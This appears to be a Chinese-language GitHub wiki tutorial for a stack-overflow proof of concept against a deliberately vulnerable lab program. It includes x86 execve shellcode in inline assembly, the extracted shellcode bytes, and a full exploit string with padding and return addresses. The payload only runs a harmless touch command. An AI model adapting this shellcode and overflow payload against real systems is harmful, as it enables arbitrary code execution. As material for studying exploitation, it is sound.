Welcome to the stack_overflow_poc wiki!

# 1. 无DEP防护时，注入shellcode
## 1.1 gcc 编译example.c
存在溢出的代码见example.c, 使用 gcc -fno-stack-protector -z execstack example.c 编译源码。使用server.py拉起example,打开端口远端监听，执行example。
## 1.2 通过信息返回，判定溢出点
![](https://github.com/yzx-fish/stack_overflow_poc/blob/master/images/1.PNG)

## 1.3 shellcode
shellcode.c
```
int main()
{
        __asm__(
        "jmp S2\n\t"
   "S1:pop %esi\n\t"
       "movl %esi,0x13(%esi)\n\t"
        "xorl %edx,%edx\n\t"
        "movl %edx,0x1b(%esi)\n\t"
        "movl %edx,0x17(%esi)\n\t"
        "movb %dl,0x12(%esi)\n\t"

        "xor %eax,%eax\n\t"
        "movb $0xb,%al\n\t"  //eax
        "mov %esi,%ebx\n\t"  //ebx
        "lea 0x13(%esi),%ecx\n\t" //ecx, and edx=0
        "int $0x80\n\t"      //execve

        //"movb $0x01,%al\n\t"
        //"mov %edx,%ebx\n\t"
        //"int $0x80\n\t"    //exit(0)

    "S2:call S1\n\t"
        ".string \"/usr/bin/touch ttt aaaabbbbcccc\"");
}

```
gcc编译后得到二进制文件，获取代码对应的payload.
> 0xeb, 0x20, 0x5e, 0x89, 0x76, 0x13, 0x31, 0xd2
0x89, 0x56, 0x1b, 0x89, 0x56, 0x17, 0x88, 0x56
0x12, 0x31, 0xc0, 0xb0, 0x0b, 0x89, 0xf3, 0x8d
0x4e, 0x13, 0xcd, 0x80, 0xb0, 0x01, 0x89, 0xd3
0xcd, 0x80, 0xe8, 0xdb, 0xff, 0xff, 0xff, 0x2f
0x75, 0x73, 0x72, 0x2f, 0x62, 0x69, 0x6e, 0x2f
0x74, 0x6f, 0x75, 0x63, 0x68, 0x20, 0x74, 0x74
0x74, 0x20, 0x61, 0x61, 0x61, 0x61, 0x62, 0x62
0x62, 0x62, 0x63, 0x63, 0x63, 0x63

## 1.4 shellcode poc利用
example进程无DEP防护，可以如下使用
>  "\xeb\x20\x5e\x89\x76\x13\x31\xd2\x89\x56\x1b\x89\x56\x17\x88\x56\x12\x31\xc0\xb0\x0b\x89\xf3\x8d\x4e\x13\xcd\x80\xb0\x01\x89\xd3\xcd\x80\xe8\xdb\xff\xff\xff\x2f\x75\x73\x72\x2f\x62\x69\x6e\x2f\x74\x6f\x75\x63\x68\x20\x74\x74\x74\x20\x61\x61\x61\x61\x62\x62\x62\x62\x63\x63\x63\x63"+"A"*38+"\xf8\x69\xc7\xbf"+"\x54\x69\xc7\xbf"

"\x54\x69\xc7\xbf"指向payload的位置，可以通过saved ebp推算出来

## 1.5 shellcode原理说明
![](https://github.com/yzx-fish/stack_overflow_poc/blob/master/images/2.PNG)
